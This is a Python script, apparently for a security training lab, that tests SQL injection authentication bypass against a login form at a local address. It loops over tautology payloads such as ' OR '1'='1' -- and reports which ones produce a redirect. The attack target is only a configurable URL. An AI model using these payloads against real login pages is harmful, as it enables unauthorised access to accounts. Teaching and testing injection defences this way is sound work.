from __future__ import annotations

import argparse
from dataclasses import dataclass

import requests
from requests import Session


"""
Educational script demonstrating SQL injection testing against the vulnerable login form.

This is designed to be run against the local training app only:
- URL: http://127.0.0.1:5000/login

Concepts touched:
- Authentication bypass via SQL injection in WHERE clause.
- Using common payloads to influence boolean logic.
"""


@dataclass
class PayloadResult:
    payload: str
    succeeded: bool
    status_code: int


def try_sqli_payload(session: Session, base_url: str, username_payload: str, password: str = "x") -> PayloadResult:
    url = f"{base_url.rstrip('/')}/login"
    resp = session.post(
        url,
        data={"username": username_payload, "password": password},
        allow_redirects=False,
    )

    # In this app, a successful login is followed by a redirect (302) to /dashboard.
    succeeded = resp.status_code in (301, 302)
    return PayloadResult(payload=username_payload, succeeded=succeeded, status_code=resp.status_code)


def main() -> None:
    parser = argparse.ArgumentParser(description="SQL injection authentication test against the training app.")
    parser.add_argument(
        "--base-url",
        default="http://127.0.0.1:5000",
        help="Base URL of the vulnerable app (default: http://127.0.0.1:5000)",
    )
    args = parser.parse_args()

    session = requests.Session()

    print("[*] Testing SQL injection payloads against login endpoint...")
    payloads = [
        # Classic tautology-based payloads
        "' OR '1'='1' --",
        "' OR '1'='1' #",
        "' OR 1=1 --",
        # Attempt comment variations
        "' OR 'a'='a'/*",
    ]

    for p in payloads:
        result = try_sqli_payload(session, args.base_url, username_payload=p)
        status = "BYPASS" if result.succeeded else "no bypass"
        print(f"  [username={p!r}] -> HTTP {result.status_code} -> {status}")

    print("\n[*] Testing normal, invalid credentials as a control...")
    control = try_sqli_payload(session, args.base_url, username_payload="nonexistent_user", password="wrong")
    print(f"  [control] HTTP {control.status_code} -> {'BYPASS' if control.succeeded else 'expected failure'}")

    print(
        "\n[NOTE] In a real engagement, you would combine this with Burp Suite/OWASP ZAP to refine payloads and "
        "inspect responses and error messages to understand the underlying SQL query and DB behavior."
    )


if __name__ == "__main__":
    main()

